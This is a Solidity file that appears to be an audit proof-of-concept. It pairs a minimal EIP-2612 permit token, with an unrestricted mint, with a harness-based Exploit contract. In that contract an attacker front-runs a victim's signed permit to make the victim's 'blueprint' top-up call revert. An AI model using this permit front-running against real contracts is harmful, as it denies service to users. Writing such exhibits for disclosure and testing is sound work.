// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";

contract PermitToken_9111_L09_r1 {
    mapping(address => uint256) public balanceOf;
    mapping(address => mapping(address => uint256)) public allowance;
    mapping(address => uint256) public nonces;
    uint256 public totalSupply;
    bytes32 public constant PERMIT_TYPEHASH = keccak256("Permit(address owner,address spender,uint256 value,uint256 nonce,uint256 deadline)");
    bytes32 public immutable DOMAIN_SEPARATOR;

    constructor() {
        DOMAIN_SEPARATOR = keccak256(abi.encode(
            keccak256("EIP712Domain(string name,string version,uint256 chainId,address verifyingContract)"),
            keccak256("PermitToken"),
            keccak256("1"),
            block.chainid,
            address(this)
        ));
    }

    function mint(address to, uint256 amount) external {
        balanceOf[to] += amount;
        totalSupply += amount;
    }

    function approve(address spender, uint256 amount) external returns (bool) {
        allowance[msg.sender][spender] = amount;
        return true;
    }

    function transferFrom(address from, address to, uint256 amount) external returns (bool) {
        require(balanceOf[from] >= amount, "balance");
        require(allowance[from][msg.sender] >= amount, "allowance");
        balanceOf[from] -= amount;
        balanceOf[to] += amount;
        allowance[from][msg.sender] -= amount;
        return true;
    }

    function getPermitDigest(address owner, address spender, uint256 value, uint256 deadline) public view returns (bytes32) {
        return keccak256(abi.encodePacked(
            "\x19\x01",
            DOMAIN_SEPARATOR,
            keccak256(abi.encode(PERMIT_TYPEHASH, owner, spender, value, nonces[owner], deadline))
        ));
    }

    function permit(address owner, address spender, uint256 value, uint256 deadline, uint8 v, bytes32 r, bytes32 s) external {
        require(block.timestamp <= deadline, "expired");
        bytes32 digest = getPermitDigest(owner, spender, value, deadline);
        address recovered = ecrecover(digest, v, r, s);
        require(recovered != address(0) && recovered == owner, "invalid sig");
        nonces[owner]++;
        allowance[owner][spender] = value;
    }
}

contract Exploit_9111_L09_r1 is ExhibitHarness {
    PermitToken_9111_L09_r1 internal token;
    address internal victim;
    address internal attacker;
    uint256 internal constant AMOUNT = 100e18;

    function exploit() internal override {
        uint256 pk = 0xB0B;
        victim = vm.addr(pk);
        attacker = address(0xA11CE);

        _victim(victim);
        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _impact("cond_victim_signature", 1);

        token = new PermitToken_9111_L09_r1();
        _measureToken(address(token));

        blueprint.addPaymentAddress(address(token));
        blueprint.setCreateAgentTokenCost(address(token), AMOUNT);
        token.mint(victim, 1000e18);

        uint256 deadline = block.timestamp + 1 days;

        (uint8 v, bytes32 r, bytes32 s) = _signPermit(pk, deadline);
        _frontRunPermit(v, r, s, deadline);

        vm.prank(victim);
        vm.expectRevert();
        token.permit(victim, address(blueprint), AMOUNT, deadline, v, r, s);

        (v, r, s) = _signPermit(pk, deadline);
        _frontRunPermit(v, r, s, deadline);

        vm.prank(victim);
        (bool ok, ) = address(blueprint).call(
            abi.encodeWithSignature("userTopUp(address,uint256)", address(token), AMOUNT)
        );
        assertFalse(ok, "victim should be DoSed");
    }

    function _signPermit(uint256 pk, uint256 deadline) internal view returns (uint8 v, bytes32 r, bytes32 s) {
        bytes32 digest = token.getPermitDigest(victim, address(blueprint), AMOUNT, deadline);
        (v, r, s) = vm.sign(pk, digest);
    }

    function _frontRunPermit(uint8 v, bytes32 r, bytes32 s, uint256 deadline) internal {
        vm.prank(attacker);
        token.permit(victim, address(blueprint), AMOUNT, deadline, v, r, s);
    }
}
